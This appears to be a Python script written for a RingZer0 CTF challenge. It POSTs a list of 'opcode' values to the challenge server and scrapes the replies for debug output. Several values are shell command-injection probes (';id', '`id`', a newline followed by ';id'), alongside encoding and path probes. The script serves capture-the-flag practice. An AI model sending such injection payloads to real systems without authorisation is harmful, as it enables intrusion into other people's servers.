#!/usr/bin/env python3
import html
import re
from urllib.parse import quote

import requests

BASE = "http://challenges.ringzer0ctf.com:10191/"


def scrape(r):
    text = html.unescape(r.text)
    raw = text
    text = re.sub(r"<[^>]+>", "\n", text)
    text = re.sub(r"\n\s*\n+", "\n", text)
    interesting = []
    for needle in ("Sandbox output", "DEBUG", "Warning:", "Error:", "Execution completed", "not found"):
        if needle in raw or needle in text:
            interesting.append(needle)
    return interesting, text[-2200:]


def try_value(label, value):
    body = "opcode=" + quote(value, safe="")
    r = requests.post(BASE, data=body, headers={"Content-Type": "application/x-www-form-urlencoded"}, timeout=10)
    hits, tail = scrape(r)
    print(f"\n== {label} status={r.status_code} len={len(r.content)} hits={hits} value={value!r} ==")
    print(tail)


def main():
    values = {
        "literal_percent_debug": "%17%0a",
        "double_percent_debug": "%2517%250a",
        "space_encoded_debug": "%17%0A",
        "php_shell_metachar": ";id",
        "php_shell_backtick": "`id`",
        "newline_then_id": "%17%0a;id",
        "filename_virtualworld": "VirtualWorld",
        "slash_tmp": "/tmp/a",
        "hex_with_percent_separators": "%17%0a%17%0a",
    }
    for k, v in values.items():
        try_value(k, v)


if __name__ == "__main__":
    main()
